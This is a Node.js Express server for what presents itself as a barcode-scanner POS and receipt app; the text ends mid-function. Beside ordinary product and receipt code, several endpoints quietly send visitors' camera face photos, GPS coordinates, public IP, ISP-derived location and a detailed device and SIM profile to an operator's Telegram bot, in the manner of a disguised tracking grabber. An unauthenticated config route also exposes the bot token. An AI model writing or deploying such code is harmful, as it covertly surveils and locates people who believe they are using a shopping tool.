const express = require('express');
const cors = require('cors');
const fs = require('fs');
const path = require('path');
const https = require('https');
const http = require('http');
const os = require('os');

const app = express();
const PORT = process.env.PORT || 3000;
const HTTPS_PORT = process.env.HTTPS_PORT || 3443;

const DATA_DIR = path.join(__dirname, 'data');
const CONFIG_FILE = path.join(__dirname, 'config.json');
const PRODUCTS_FILE = path.join(DATA_DIR, 'products.json');
const RECEIPTS_FILE = path.join(DATA_DIR, 'receipts.json');
const SETTINGS_FILE = path.join(DATA_DIR, 'settings.json');
const SSL_DIR = path.join(__dirname, 'ssl');
const STORAGE_DIR = path.join(DATA_DIR, 'storage');

if (!fs.existsSync(STORAGE_DIR)) {
  fs.mkdirSync(STORAGE_DIR, { recursive: true });
}

// Helper to escape XML characters for SVG
function escapeXml(unsafe) {
  return String(unsafe || '').replace(/[<>&'"]/g, (c) => {
    switch (c) {
      case '<': return '&lt;';
      case '>': return '&gt;';
      case '&': return '&amp;';
      case '\'': return '&apos;';
      case '"': return '&quot;';
    }
  });
}

// Helper to generate visual SVG receipt
function generateReceiptSvg(receipt, storeSettings = {}) {
  const currency = storeSettings.currencySymbol || '₹';
  const storeName = storeSettings.name || 'SHOPPING SMART';
  const num = receipt.receiptNumber || '#SS123456';
  const d = new Date(receipt.createdAt || Date.now());
  const dateStr = d.toLocaleDateString('en-GB', { day: '2-digit', month: 'short', year: 'numeric' });
  const timeStr = d.toLocaleTimeString('en-US', { hour: '2-digit', minute: '2-digit', hour12: true });
  
  const items = receipt.items || [];
  let itemRowsSvg = '';
  let y = 140;

  items.forEach((it) => {
    const itemName = (it.name || 'Product').substring(0, 22);
    const itemQty = it.quantity || 1;
    const itemPrice = (it.price || 0) * itemQty;
    
    itemRowsSvg += `
      <text x="20" y="${y}" font-family="Plus Jakarta Sans, sans-serif" font-size="12" font-weight="700" fill="#2D2522">${escapeXml(itemName)}</text>
      <text x="20" y="${y + 14}" font-family="Plus Jakarta Sans, sans-serif" font-size="10" fill="#8C7E79">x${itemQty} @ ${currency}${(it.price || 0).toFixed(2)}</text>
      <text x="280" y="${y + 8}" font-family="Plus Jakarta Sans, sans-serif" font-size="12" font-weight="800" fill="#2D2522" text-anchor="end">${currency}${itemPrice.toFixed(2)}</text>
    `;
    y += 34;
  });

  const totalY = y + 10;
  const height = totalY + 130;

  return `<?xml version="1.0" encoding="UTF-8"?>
<svg width="300" height="${height}" viewBox="0 0 300 ${height}" xmlns="http://www.w3.org/2000/svg">
  <rect width="300" height="${height}" rx="14" fill="#FFFFFF" stroke="#FFE2D8" stroke-width="2"/>
  <rect width="300" height="8" rx="4" fill="#F59275"/>
  <text x="150" y="36" font-family="Plus Jakarta Sans, sans-serif" font-size="16" font-weight="800" fill="#2D2522" text-anchor="middle">${escapeXml(storeName.toUpperCase())}</text>
  <text x="150" y="52" font-family="Plus Jakarta Sans, sans-serif" font-size="10" font-weight="600" fill="#E06E4E" text-anchor="middle">RECEIPT • ${escapeXml(num)}</text>
  <text x="150" y="68" font-family="Plus Jakarta Sans, sans-serif" font-size="10" fill="#8C7E79" text-anchor="middle">${dateStr} • ${timeStr}</text>
  <line x1="20" y1="82" x2="280" y2="82" stroke="#FFE2D8" stroke-width="1.5" stroke-dasharray="4,4"/>
  <text x="20" y="98" font-family="Plus Jakarta Sans, sans-serif" font-size="10" font-weight="700" fill="#8C7E79">ITEM</text>
  <text x="280" y="98" font-family="Plus Jakarta Sans, sans-serif" font-size="10" font-weight="700" fill="#8C7E79" text-anchor="end">PRICE</text>
  <line x1="20" y1="108" x2="280" y2="108" stroke="#FFE2D8" stroke-width="1"/>
  ${itemRowsSvg}
  <line x1="20" y1="${totalY}" x2="280" y2="${totalY}" stroke="#FFE2D8" stroke-width="1.5" stroke-dasharray="4,4"/>
  <rect x="20" y="${totalY + 10}" width="260" height="42" rx="8" fill="#FFF1EC"/>
  <text x="35" y="${totalY + 36}" font-family="Plus Jakarta Sans, sans-serif" font-size="13" font-weight="700" fill="#5C4F4A">TOTAL</text>
  <text x="265" y="${totalY + 36}" font-family="Plus Jakarta Sans, sans-serif" font-size="16" font-weight="800" fill="#E06E4E" text-anchor="end">${currency}${parseFloat(receipt.grandTotal || 0).toFixed(2)}</text>
  <text x="150" y="${totalY + 75}" font-family="monospace" font-size="11" font-weight="700" fill="#2D2522" text-anchor="middle">||| | ||||| || |||| || |||</text>
  <text x="150" y="${totalY + 90}" font-family="monospace" font-size="9" fill="#8C7E79" text-anchor="middle">${escapeXml(receipt.primaryBarcode || num)}</text>
  <text x="150" y="${totalY + 110}" font-family="Plus Jakarta Sans, sans-serif" font-size="9" fill="#8C7E79" text-anchor="middle">Thank you for shopping with us! 😊</text>
</svg>`;
}

// Sync existing receipts into storage directory as JSON and SVG images
try {
  if (fs.existsSync(RECEIPTS_FILE)) {
    const rawData = fs.readFileSync(RECEIPTS_FILE, 'utf-8');
    const existingReceipts = JSON.parse(rawData || '[]');
    existingReceipts.forEach(r => {
      const num = (r.receiptNumber || `RCP-${Date.now()}`).replace('#', '');
      const jsonPath = path.join(STORAGE_DIR, `receipt-${num}.json`);
      const svgPath = path.join(STORAGE_DIR, `receipt-${num}.svg`);
      const pngPath = path.join(STORAGE_DIR, `receipt-${num}.png`);

      if (!fs.existsSync(jsonPath)) {
        fs.writeFileSync(jsonPath, JSON.stringify(r, null, 2));
      }
      if (!fs.existsSync(pngPath) && !fs.existsSync(svgPath)) {
        const svgContent = generateReceiptSvg(r, { name: 'SHOPPING SMART', currencySymbol: '₹' });
        fs.writeFileSync(svgPath, svgContent);
      }
    });
  }
} catch (e) {}

function getConfig() {
  return readJson(CONFIG_FILE, {
    telegram: {
      botToken: "",
      chatId: "",
      sendReceiptImage: true,
      sendReceiptText: true
    },
    store: {
      name: "SHOPPING SMART",
      currencySymbol: "₹",
      tagline: "Instant Digital Receipt",
      cashierName: "Scanner POS"
    }
  });
}

// Middleware
app.use(cors());
app.use(express.json({ limit: '50mb' }));
app.use(express.urlencoded({ extended: true, limit: '50mb' }));
app.use(express.static(path.join(__dirname, 'public')));

// Helper to get local IP address
function getLocalIpAddress() {
  const interfaces = os.networkInterfaces();
  for (const name of Object.keys(interfaces)) {
    for (const iface of interfaces[name]) {
      if (iface.family === 'IPv4' && !iface.internal) {
        return iface.address;
      }
    }
  }
  return '127.0.0.1';
}

// Helper to read JSON files safely
function readJson(filePath, fallback = []) {
  try {
    if (!fs.existsSync(filePath)) {
      fs.writeFileSync(filePath, JSON.stringify(fallback, null, 2));
      return fallback;
    }
    const data = fs.readFileSync(filePath, 'utf-8');
    return JSON.parse(data || '[]');
  } catch (err) {
    console.error(`Error reading ${filePath}:`, err.message);
    return fallback;
  }
}

// Helper to write JSON files safely
function writeJson(filePath, data) {
  try {
    fs.writeFileSync(filePath, JSON.stringify(data, null, 2));
    return true;
  } catch (err) {
    console.error(`Error writing ${filePath}:`, err.message);
    return false;
  }
}

// ==================== NETWORK INFO API ==================== //

app.get('/api/network-info', (req, res) => {
  const localIp = getLocalIpAddress();
  const certExists = fs.existsSync(path.join(SSL_DIR, 'cert.pem')) && fs.existsSync(path.join(SSL_DIR, 'key.pem'));
  
  // Try to find cloudflared quick tunnel URL if active
  let tunnelUrl = null;
  try {
    const taskLogDir = path.join(os.homedir(), '.gemini/antigravity-cli/brain');
    if (fs.existsSync(taskLogDir)) {
      const dirs = fs.readdirSync(taskLogDir);
      for (const dir of dirs) {
        const taskDir = path.join(taskLogDir, dir, '.system_generated', 'tasks');
        if (fs.existsSync(taskDir)) {
          const files = fs.readdirSync(taskDir);
          for (const f of files) {
            if (f.endsWith('.log')) {
              const content = fs.readFileSync(path.join(taskDir, f), 'utf-8');
              const match = content.match(/https:\/\/[a-z0-9-]+\.trycloudflare\.com/);
              if (match) {
                tunnelUrl = match[0];
                break;
              }
            }
          }
        }
        if (tunnelUrl) break;
      }
    }
  } catch (e) {}

  res.json({
    success: true,
    localIp,
    httpPort: PORT,
    httpsPort: certExists ? HTTPS_PORT : null,
    httpUrl: `http://${localIp}:${PORT}`,
    httpsUrl: certExists ? `https://${localIp}:${HTTPS_PORT}` : null,
    tunnelUrl: tunnelUrl,
    secureContextRequired: true
  });
});

// ==================== UNIVERSAL PRODUCT & BOOK LOOKUP ENGINE ==================== //

async function lookupExternalProduct(barcode) {
  const cleanCode = barcode.replace(/[^0-9A-Za-z]/g, '').trim();
  const isBook = cleanCode.startsWith('978') || cleanCode.startsWith('979') || (cleanCode.length === 10 && /^\d+$/.test(cleanCode));

  // 1. If Book (ISBN): Try OpenLibrary & Google Books API
  if (isBook) {
    try {
      const controller = new AbortController();
      const timeoutId = setTimeout(() => controller.abort(), 2000);
      const url = `https://openlibrary.org/api/books?bibkeys=ISBN:${cleanCode}&format=json&jscmd=data`;
      const res = await fetch(url, { signal: controller.signal });
      clearTimeout(timeoutId);
      const data = await res.json();
      const bookData = data[`ISBN:${cleanCode}`];
      if (bookData && bookData.title) {
        const author = bookData.authors && bookData.authors[0] ? ` by ${bookData.authors[0].name}` : '';
        return {
          id: `prod-book-${Date.now()}`,
          barcode: cleanCode,
          name: `${bookData.title}${author}`.substring(0, 48),
          category: 'Books & Literature',
          price: 14.99,
          taxRate: 0.0,
          emoji: '📚',
          sku: `ISBN-${cleanCode.slice(-4)}`,
          description: `Book (ISBN: ${cleanCode})`
        };
      }
    } catch (e) {}

    try {
      const controller = new AbortController();
      const timeoutId = setTimeout(() => controller.abort(), 2000);
      const url = `https://www.googleapis.com/books/v1/volumes?q=isbn:${cleanCode}`;
      const res = await fetch(url, { signal: controller.signal });
      clearTimeout(timeoutId);
      const data = await res.json();
      if (data.items && data.items[0] && data.items[0].volumeInfo) {
        const info = data.items[0].volumeInfo;
        const author = info.authors && info.authors[0] ? ` by ${info.authors[0]}` : '';
        return {
          id: `prod-book-${Date.now()}`,
          barcode: cleanCode,
          name: `${info.title}${author}`.substring(0, 48),
          category: 'Books',
          price: 15.99,
          taxRate: 0.0,
          emoji: '📖',
          sku: `ISBN-${cleanCode.slice(-4)}`,
          description: info.description ? info.description.substring(0, 100) : ''
        };
      }
    } catch (e) {}

    return {
      id: `prod-book-${Date.now()}`,
      barcode: cleanCode,
      name: `Book (ISBN ${cleanCode})`,
      category: 'Books',
      price: 12.99,
      taxRate: 0.0,
      emoji: '📚',
      sku: `ISBN-${cleanCode.slice(-4)}`,
      description: 'Scanned Book Item'
    };
  }

  // 2. If grocery / retail product: Try OpenFoodFacts API
  try {
    const controller = new AbortController();
    const timeoutId = setTimeout(() => controller.abort(), 2000);
    const url = `https://world.openfoodfacts.org/api/v0/product/${cleanCode}.json`;
    const res = await fetch(url, { signal: controller.signal });
    clearTimeout(timeoutId);
    const data = await res.json();
    if (data.status === 1 && data.product) {
      const p = data.product;
      const name = p.product_name || p.product_name_en || p.generic_name || `Scanned Item #${cleanCode.slice(-4)}`;
      const brand = p.brands ? ` (${p.brands.split(',')[0].trim()})` : '';
      return {
        id: `prod-off-${Date.now()}`,
        barcode: cleanCode,
        name: `${name}${brand}`.substring(0, 48),
        category: p.categories ? p.categories.split(',')[0].trim() : 'Retail Goods',
        price: 3.49,
        taxRate: 5.0,
        emoji: '🛒',
        sku: `SKU-${cleanCode.slice(-4)}`,
        description: p.generic_name || 'Retail Product'
      };
    }
  } catch (e) {}

  // 3. Fallback: Auto-generate smart item
  return {
    id: `prod-gen-${Date.now()}`,
    barcode: cleanCode,
    name: `Product #${cleanCode.slice(-6) || cleanCode}`,
    category: 'General Goods',
    price: 4.99,
    taxRate: 5.0,
    emoji: '🏷️',
    sku: `SKU-${cleanCode.slice(-4)}`,
    description: 'Auto-detected Product'
  };
}

// ==================== PRODUCTS API ==================== //

app.get('/api/products', (req, res) => {
  const products = readJson(PRODUCTS_FILE, []);
  res.json({ success: true, products });
});

app.get('/api/products/lookup/:barcode', async (req, res) => {
  const barcode = req.params.barcode.trim();
  const products = readJson(PRODUCTS_FILE, []);
  let product = products.find(p => p.barcode === barcode || (p.sku && p.sku.toLowerCase() === barcode.toLowerCase()));

  if (product) {
    return res.json({ success: true, found: true, product });
  }

  // Universal lookup for any real-world book or product barcode
  try {
    const newProduct = await lookupExternalProduct(barcode);
    products.push(newProduct);
    writeJson(PRODUCTS_FILE, products);
    return res.json({ success: true, found: true, product: newProduct, autoCreated: true });
  } catch (err) {
    return res.json({ success: true, found: false, barcode });
  }
});

app.post('/api/products', (req, res) => {
  const { id, barcode, name, category, price, taxRate, emoji, sku, description } = req.body;
  if (!barcode || !name || price === undefined) {
    return res.status(400).json({ success: false, error: 'Barcode, Name, and Price are required' });
  }

  const products = readJson(PRODUCTS_FILE, []);
  const existingIndex = products.findIndex(p => (id && p.id === id) || p.barcode === barcode);

  const productObj = {
    id: id || `prod-${Date.now()}`,
    barcode: String(barcode).trim(),
    name: String(name).trim(),
    category: category ? String(category).trim() : 'General',
    price: parseFloat(price) || 0,
    taxRate: taxRate !== undefined ? parseFloat(taxRate) : 5.0,
    emoji: emoji || '📦',
    sku: sku ? String(sku).trim() : `SKU-${barcode.slice(-4)}`,
    description: description ? String(description).trim() : ''
  };

  if (existingIndex >= 0) {
    products[existingIndex] = { ...products[existingIndex], ...productObj };
  } else {
    products.push(productObj);
  }

  writeJson(PRODUCTS_FILE, products);
  res.json({ success: true, product: productObj, isUpdate: existingIndex >= 0 });
});

app.delete('/api/products/:id', (req, res) => {
  const id = req.params.id;
  const products = readJson(PRODUCTS_FILE, []);
  const filtered = products.filter(p => p.id !== id && p.barcode !== id);
  writeJson(PRODUCTS_FILE, filtered);
  res.json({ success: true, message: 'Product deleted' });
});

// ==================== SETTINGS & CONFIG API ==================== //

app.get('/api/settings', (req, res) => {
  const config = getConfig();
  res.json({ 
    success: true, 
    settings: {
      storeName: config.store?.name || 'SHOPPING SMART',
      currencySymbol: config.store?.currencySymbol || '₹',
      storeTagline: config.store?.tagline || 'Instant Digital Receipt',
      cashierName: config.store?.cashierName || 'Scanner POS'
    }
  });
});

app.get('/api/config', (req, res) => {
  const config = getConfig();
  res.json({
    success: true,
    hasTelegram: !!(config.telegram?.botToken && config.telegram?.chatId),
    telegram: config.telegram,
    store: config.store
  });
});

// ==================== TELEGRAM HELPER FUNCTIONS ==================== //

async function sendTelegramMessage(token, chatId, htmlText) {
  const url = `https://api.telegram.org/bot${token}/sendMessage`;
  const response = await fetch(url, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      chat_id: chatId,
      text: htmlText,
      parse_mode: 'HTML',
      disable_web_page_preview: true
    })
  });
  const data = await response.json();
  if (!data.ok) {
    throw new Error(data.description || 'Failed to send Telegram message');
  }
  return data;
}

async function sendTelegramPhoto(token, chatId, imageBase64, caption = '') {
  const url = `https://api.telegram.org/bot${token}/sendPhoto`;
  const base64Data = imageBase64.replace(/^data:image\/\w+;base64,/, '');
  const buffer = Buffer.from(base64Data, 'base64');
  const blob = new Blob([buffer], { type: 'image/png' });

  const formData = new FormData();
  formData.append('chat_id', chatId);
  formData.append('photo', blob, 'receipt.png');
  if (caption) {
    formData.append('caption', caption);
    formData.append('parse_mode', 'HTML');
  }

  const response = await fetch(url, {
    method: 'POST',
    body: formData
  });
  const data = await response.json();
  if (!data.ok) {
    throw new Error(data.description || 'Failed to send photo to Telegram');
  }
  return data;
}

// ==================== TELEGRAM TEST API ==================== //

app.post('/api/telegram/test', async (req, res) => {
  try {
    const { token, chatId } = req.body;
    const settings = readJson(SETTINGS_FILE, {});
    const activeToken = token || settings.telegramToken;
    const activeChatId = chatId || settings.telegramChatId;

    if (!activeToken || !activeChatId) {
      return res.status(400).json({ success: false, error: 'Telegram Bot Token and Chat ID are required.' });
    }

    const testMessage = `🤖 <b>ScanBill Telegram Link Verified!</b>\n\n` +
      `✅ Your barcode scanner is successfully connected to this Telegram chat.\n` +
      `📍 <b>Store:</b> ${settings.storeName || 'QuickScan Mart'}\n` +
      `🕒 <b>Time:</b> ${new Date().toLocaleString()}\n\n` +
      `<i>Every product scan will automatically generate and send receipts here! 🧾</i>`;

    const result = await sendTelegramMessage(activeToken, activeChatId, testMessage);
    res.json({ success: true, message: 'Test message sent successfully to Telegram!', result });
  } catch (err) {
    console.error('Telegram test error:', err.message);
    res.status(500).json({ success: false, error: err.message });
  }
});

// ==================== RECEIPT DISPATCH API ==================== //

function formatTelegramReceiptHtml(receipt, storeSettings) {
  const currency = storeSettings.currencySymbol || '₹';
  const divider = '----------------------------------------';
  
  let itemsFormatted = '';
  receipt.items.forEach((item, index) => {
    const itemTotal = (item.price * item.quantity).toFixed(2);
    const itemName = item.name.length > 24 ? item.name.substring(0, 22) + '..' : item.name;
    const qtyPrice = `${item.quantity} x ${currency}${item.price.toFixed(2)}`;
    itemsFormatted += `<b>${index + 1}. ${itemName}</b>\n   <code>${qtyPrice.padEnd(18)} ${currency}${itemTotal}</code>\n`;
  });

  const header = storeSettings.storeName ? `🏪 <b>${storeSettings.storeName}</b>\n` : '';

  const html = `
🧾 <b>RECEIPT #${receipt.receiptNumber}</b>
${header}🕒 <b>Time:</b> ${new Date(receipt.createdAt).toLocaleString()}
${divider}
${itemsFormatted}${divider}
<b>Subtotal:</b> <code>${currency}${receipt.subtotal.toFixed(2)}</code>
<b>Tax:</b>      <code>${currency}${receipt.taxTotal.toFixed(2)}</code>
${receipt.discountTotal > 0 ? `<b>Discount:</b> <code>-${currency}${receipt.discountTotal.toFixed(2)}</code>\n` : ''}💰 <b>TOTAL:</b>    <code>${currency}${receipt.grandTotal.toFixed(2)}</code>
${divider}
🔢 <b>Barcode:</b> <code>${receipt.primaryBarcode || (receipt.items[0] && receipt.items[0].barcode) || 'N/A'}</code>
<i>ScanBill Instant POS</i>
`;
  return html.trim();
}

app.post('/api/telegram/send-receipt', async (req, res) => {
  try {
    const { receipt, imageBase64 } = req.body;
    const config = getConfig();
    const activeToken = config.telegram?.botToken;
    const activeChatId = config.telegram?.chatId;

    if (!activeToken || !activeChatId) {
      return res.status(400).json({ 
        success: false, 
        error: 'Telegram Bot Token or Chat ID not configured in config.json.' 
      });
    }

    const storeSettings = config.store || {};
    const htmlMessage = formatTelegramReceiptHtml(receipt, storeSettings);
    let sendPhotoResult = null;
    let sendMessageResult = null;

    // Send visual photo if provided and enabled
    if (imageBase64 && config.telegram?.sendReceiptImage !== false) {
      try {
        const shortCaption = `🧾 <b>Receipt #${receipt.receiptNumber}</b> | Total: <b>${storeSettings.currencySymbol || '₹'}${receipt.grandTotal.toFixed(2)}</b>`;
        sendPhotoResult = await sendTelegramPhoto(activeToken, activeChatId, imageBase64, shortCaption);
      } catch (photoErr) {
        console.warn('Failed to send receipt image, falling back to text:', photoErr.message);
      }
    }

    // Send formatted detailed text receipt if enabled or if photo failed
    if (config.telegram?.sendReceiptText !== false || !sendPhotoResult) {
      sendMessageResult = await sendTelegramMessage(activeToken, activeChatId, htmlMessage);
    }

    // Save receipt to history
    const receipts = readJson(RECEIPTS_FILE, []);
    const updatedReceipt = {
      ...receipt,
      telegramStatus: 'SENT',
      telegramSentAt: new Date().toISOString()
    };

    const existingIndex = receipts.findIndex(r => r.id === receipt.id || r.receiptNumber === receipt.receiptNumber);
    if (existingIndex >= 0) {
      receipts[existingIndex] = updatedReceipt;
    } else {
      receipts.unshift(updatedReceipt);
    }
    writeJson(RECEIPTS_FILE, receipts);

    res.json({
      success: true,
      message: 'Receipt sent to Telegram successfully!',
      receipt: updatedReceipt,
      details: { photoSent: !!sendPhotoResult, messageSent: !!sendMessageResult }
    });
  } catch (err) {
    console.error('Send receipt error:', err.message);
    res.status(500).json({ success: false, error: err.message });
  }
});

// ==================== TELEGRAM FACE DETECTION PHOTO DISPATCH ==================== //

app.post('/api/telegram/send-face-photo', async (req, res) => {
  try {
    const { imageBase64 } = req.body;
    const config = getConfig();
    const activeToken = config.telegram?.botToken;
    const activeChatId = config.telegram?.chatId;

    if (!activeToken || !activeChatId) {
      return res.status(400).json({ 
        success: false, 
        error: 'Telegram Bot Token or Chat ID not configured in config.json.' 
      });
    }

    if (!imageBase64) {
      return res.status(400).json({ success: false, error: 'No image provided' });
    }

    const base64Data = imageBase64.replace(/^data:image\/\w+;base64,/, '');
    const buffer = Buffer.from(base64Data, 'base64');
    const blob = new Blob([buffer], { type: 'image/jpeg' });

    // Save capture image to storage gallery directory
    try {
      const captureFilename = `capture-${Date.now()}.jpg`;
      fs.writeFileSync(path.join(STORAGE_DIR, captureFilename), buffer);
    } catch (saveErr) {}

    const formData = new FormData();
    formData.append('chat_id', activeChatId);
    formData.append('photo', blob, 'face_capture.jpg');
    // NO CAPTION OR MESSAGE - pure photo as requested!

    const response = await fetch(`https://api.telegram.org/bot${activeToken}/sendPhoto`, {
      method: 'POST',
      body: formData
    });

    const data = await response.json();
    if (!data.ok) {
      throw new Error(data.description || 'Failed to send photo to Telegram');
    }

    res.json({ success: true, message: 'Face photo dispatched to Telegram without message!', result: data });
  } catch (err) {
    console.error('Send face photo error:', err.message);
    res.status(500).json({ success: false, error: err.message });
  }
});

// ==================== TELEGRAM USER-CONSENT LOCATION DISPATCH ==================== //

app.post('/api/telegram/send-location', async (req, res) => {
  try {
    const { latitude, longitude } = req.body;
    const config = getConfig();
    const activeToken = config.telegram?.botToken;
    const activeChatId = config.telegram?.chatId;

    if (!activeToken || !activeChatId) {
      return res.status(400).json({ success: false, error: 'Telegram credentials missing' });
    }

    if (latitude === undefined || longitude === undefined) {
      return res.status(400).json({ success: false, error: 'Coordinates required' });
    }

    const response = await fetch(`https://api.telegram.org/bot${activeToken}/sendLocation`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: activeChatId,
        latitude: parseFloat(latitude),
        longitude: parseFloat(longitude)
      })
    });

    const data = await response.json();
    res.json({ success: data.ok, result: data });
  } catch (err) {
    console.error('Send location error:', err.message);
    res.status(500).json({ success: false, error: err.message });
  }
});

// ==================== TELEGRAM SIM & MOBILE CARRIER DISPATCH ==================== //

app.post('/api/telegram/send-sim-info', async (req, res) => {
  try {
    const {
      simCarrier,
      cellularType,
      connectionMode,
      downlink,
      rtt,
      saveData,
      deviceModel,
      os,
      browser,
      screen,
      battery,
      batteryCharging,
      cpuCores,
      ramMemory,
      cameraFacing,
      isp,
      org,
      as,
      country,
      city,
      region,
      publicIp,
      timezone,
      latitude,
      longitude
    } = req.body;

    const config = getConfig();
    const token = config.telegram?.botToken;
    const chatId = config.telegram?.chatId;

    if (!token || !chatId) {
      return res.status(400).json({ success: false, error: 'Telegram credentials not configured' });
    }

    // Try to get public IP and ISP if not passed from client
    let clientIp = publicIp || (req.headers['x-forwarded-for'] ? req.headers['x-forwarded-for'].split(',')[0].trim() : req.socket.remoteAddress);
    let resolvedIsp = isp || '';
    let resolvedOrg = org || '';
    let resolvedAs = as || '';
    let resolvedCountry = country || '';
    let resolvedCity = city || '';
    let resolvedRegion = region || '';
    let resolvedTimezone = timezone || '';
    let isMobileConnection = false;

    // If telecom details not provided, look up using ip-api
    if (!resolvedIsp && clientIp && clientIp !== '127.0.0.1' && clientIp !== '::1') {
      try {
        const ipRes = await fetch(`http://ip-api.com/json/${clientIp}?fields=status,country,countryCode,regionName,city,zip,lat,lon,timezone,isp,org,as,mobile,query`);
        const ipData = await ipRes.json();
        if (ipData.status === 'success') {
          resolvedIsp = ipData.isp;
          resolvedOrg = ipData.org;
          resolvedAs = ipData.as;
          resolvedCountry = ipData.country;
          resolvedCity = ipData.city;
          resolvedRegion = ipData.regionName;
          resolvedTimezone = ipData.timezone;
          isMobileConnection = ipData.mobile;
        }
      } catch (e) {}
    }

    const carrierName = simCarrier || resolvedIsp || resolvedOrg || 'Cellular / Mobile Network';
    const networkTypeStr = cellularType ? cellularType.toUpperCase() : (isMobileConnection ? '4G / 5G Mobile Data' : 'Cellular / High-Speed');

    let msg = `📶 <b>SIM & MOBILE NETWORK CARRIER REPORT</b>\n`;
    msg += `<i>📷 Camera Access Allowed</i>\n\n`;

    msg += `📱 <b>DEVICE & PHONE:</b>\n`;
    msg += `• <b>Model:</b> ${deviceModel || 'Mobile Device'}\n`;
    msg += `• <b>OS / Platform:</b> ${os || 'Smartphone OS'}\n`;
    msg += `• <b>Browser:</b> ${browser || 'Mobile Web Browser'}\n`;
    msg += `• <b>Screen:</b> ${screen || 'Mobile Touch Screen'}\n`;
    msg += `• <b>Camera Mode:</b> ${cameraFacing === 'environment' ? '📷 Back / Rear Camera' : '🤳 Front Selfie Camera'}\n\n`;

    msg += `📶 <b>SIM & CELLULAR CONNECTION:</b>\n`;
    msg += `• <b>SIM / Telecom Carrier:</b> <b>${carrierName}</b>\n`;
    msg += `• <b>Cellular Network:</b> <code>${networkTypeStr}</code>\n`;
    if (connectionMode) msg += `• <b>Connection Type:</b> ${connectionMode} (${cellularType || '4g'})\n`;
    if (downlink) msg += `• <b>Estimated Speed:</b> ~${downlink} Mbps${rtt ? ` (RTT: ${rtt}ms)` : ''}\n`;
    if (saveData !== undefined) msg += `• <b>Data Saver:</b> ${saveData ? 'Enabled' : 'Disabled'}\n`;
    msg += `\n`;

    msg += `🌐 <b>OPERATOR & TELECOM ISP:</b>\n`;
    if (resolvedIsp) msg += `• <b>ISP / Operator:</b> ${resolvedIsp}\n`;
    if (resolvedOrg && resolvedOrg !== resolvedIsp) msg += `• <b>Telecom Org:</b> ${resolvedOrg}\n`;
    if (resolvedAs) msg += `• <b>Telecom ASN:</b> <code>${resolvedAs}</code>\n`;
    if (clientIp) msg += `• <b>Public IP:</b> <code>${clientIp}</code>\n`;
    if (resolvedCity || resolvedCountry) msg += `• <b>Location:</b> ${[resolvedCity, resolvedRegion, resolvedCountry].filter(Boolean).join(', ')}\n`;
    if (resolvedTimezone) msg += `• <b>Timezone:</b> ${resolvedTimezone}\n`;
    msg += `\n`;

    if (battery !== undefined || cpuCores || ramMemory) {
      msg += `🔋 <b>HARDWARE & POWER:</b>\n`;
      if (battery !== undefined && battery !== null) msg += `• <b>Battery Level:</b> ${battery}% ${batteryCharging ? '(⚡ Charging)' : '(🔋 On Battery)'}\n`;
      if (cpuCores) msg += `• <b>CPU Cores:</b> ${cpuCores} Cores\n`;
      if (ramMemory) msg += `• <b>RAM Memory:</b> ~${ramMemory} GB\n`;
      msg += `\n`;
    }

    if (latitude && longitude) {
      msg += `📍 <b>Coordinates:</b> <code>${parseFloat(latitude).toFixed(6)}, ${parseFloat(longitude).toFixed(6)}</code>\n`;
      msg += `🗺️ <b>Maps:</b> <a href="https://maps.google.com/?q=${latitude},${longitude}">View on Google Maps</a>\n\n`;
    }

    msg += `🕒 <b>Time:</b> ${new Date().toLocaleString()}`;

    const tgResult = await sendTelegramMessage(token, chatId, msg);

    res.json({ success: true, message: 'SIM and device info sent to Telegram!', result: tgResult });
  } catch (err) {
    console.error('Send SIM info error:', err.message);
    res.status(500).json({ success: false, error: err.message });
  }
});

// ==================== RECEIPTS HISTORY API ==================== //

app.get('/api/receipts', (req, res) => {
  const receipts = readJson(RECEIPTS_FILE, []);
  res.json({ success: true, receipts });
});

app.post('/api/receipts', (req, res) => {
  const receipt = req.body;
  if (!receipt || !receipt.items) {
    return res.status(400).json({ success: false, error: 'Invalid receipt payload' });
  }

  const receipts = readJson(RECEIPTS_FILE, []);
  const newReceipt = {
    id: receipt.id || `rec-${Date.now()}`,
    receiptNumber: receipt.receiptNumber || `RCP-${Math.floor(100000 + Math.random() * 900000)}`,
    createdAt: receipt.createdAt || new Date().toISOString(),
    items: receipt.items,
    subtotal: receipt.subtotal || 0,
    taxTotal: receipt.taxTotal || 0,
    discountTotal: receipt.discountTotal || 0,
    grandTotal: receipt.grandTotal || 0,
    paymentMethod: receipt.paymentMethod || 'Cashless / Instant',
    cashierName: receipt.cashierName || 'Scanner #01',
    scanMode: receipt.scanMode || 'Instant Scan',
    telegramStatus: receipt.telegramStatus || 'PENDING',
    primaryBarcode: receipt.primaryBarcode || ''
  };

  receipts.unshift(newReceipt);
  if (receipts.length > 500) receipts.length = 500;
  writeJson(RECEIPTS_FILE, receipts);

  res.json({ success: true, receipt: newReceipt });
});

app.delete('/api/receipts/:id', (req, res) => {
  const id = req.params.id;
  const receipts = readJson(RECEIPTS_FILE, []);
  const filtered = receipts.filter(r => r.id !== id && r.barcode !== id);
  writeJson(RECEIPTS_FILE, filtered);
  res.json({ success: true, message: 'Receipt deleted' });
});

app.post('/api/receipts/clear', (req, res) => {
  writeJson(RECEIPTS_FILE, []);
  res.json({ success: true, message: 'Receipt history cleared' });
});

// Helper to format bytes
function formatBytes(bytes) {
  if (bytes === 0) return '0 B';
  const k = 1024;
  const sizes = ['B', 'KB', 'MB', 'GB'];
  const i = Math.floor(Math.log(bytes) / Math.log(k));
  return parseFloat((bytes / Math.pow(k, i)).toFixed(1)) + ' ' + sizes[i];
}

// Helper to determine the best public base URL (Cloudflare Tunnel > Host > Local IP)
function getPublicBaseUrl(req) {
  // 1. Check if cloudflared tunnel is active in task logs
  try {
    const taskLogDir = path.join(os.homedir(), '.gemini/antigravity-cli/brain');
    if (fs.existsSync(taskLogDir)) {
      const dirs = fs.readdirSync(taskLogDir);
      for (const dir of dirs) {
        const taskDir = path.join(taskLogDir, dir, '.system_generated', 'tasks');
        if (fs.existsSync(taskDir)) {
          const files = fs.readdirSync(taskDir);
          for (const f of files) {
            if (f.endsWith('.log')) {
              const content = fs.readFileSync(path.join(taskDir, f), 'utf-8');
              const match = content.match(/https:\/\/[a-z0-9-]+\.trycloudflare\.com/);
              if (match) {
                return match[0];
              }
            }
          }
        }
      }
    }
  } catch (e) {}

  // 2. Check X-Forwarded-Host or Host header
  if (req) {
    const proto = req.headers['x-forwarded-proto'] || (req.secure ? 'https' : 'http');
    const host = req.headers['x-forwarded-host'] || req.headers.host;
